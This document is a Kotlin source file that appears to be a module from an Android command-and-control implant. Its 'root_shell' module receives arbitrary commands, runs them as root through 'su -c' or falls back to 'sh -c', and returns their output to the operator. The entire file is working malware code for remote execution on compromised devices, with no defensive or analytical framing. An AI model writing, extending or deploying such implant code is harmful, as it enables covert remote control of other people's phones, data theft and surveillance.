package com.c2.implant.modules

import android.content.Context
import com.c2.implant.core.J
import kotlinx.serialization.json.JsonObject
import java.io.BufferedReader
import java.io.InputStreamReader

class RootShellModule : Module {
    override val name = "root_shell"

    override suspend fun execute(ctx: Context, args: JsonObject): JsonObject {
        val cmd = J.str(args, "cmd") ?: J.str(args, "command") ?: ""
        if (cmd.isEmpty()) {
            return J.obj().put("status", "error").put("error", "missing_cmd").build()
        }
        val timeoutMs = J.long(args, "timeout_ms") ?: 15000L

        fun run(prefix: Array<String>): Triple<Int, String, String> {
            return try {
                val pb = ProcessBuilder(*(prefix + arrayOf(cmd)))
                pb.redirectErrorStream(true)
                val proc = pb.start()
                val reader = BufferedReader(InputStreamReader(proc.inputStream))
                val sb = StringBuilder()
                val deadline = System.currentTimeMillis() + timeoutMs
                var line: String? = reader.readLine()
                while (line != null) {
                    sb.append(line).append('\n')
                    if (System.currentTimeMillis() > deadline) break
                    line = reader.readLine()
                }
                val code = proc.waitFor()
                Triple(code, sb.toString(), "ok")
            } catch (t: Throwable) {
                Triple(-1, "exec_error:${t.message}", "err")
            }
        }

        val su = run(arrayOf("su", "-c"))
        val (code, output, method) = if (su.third == "ok") su
        else { val sh = run(arrayOf("sh", "-c")); Triple(sh.first, sh.second, "sh") }

        return J.obj()
            .put("status", "ok")
            .put("method", if (method == "err") "sh" else method)
            .put("exit", code)
            .put("output", output)
            .build()
    }
}
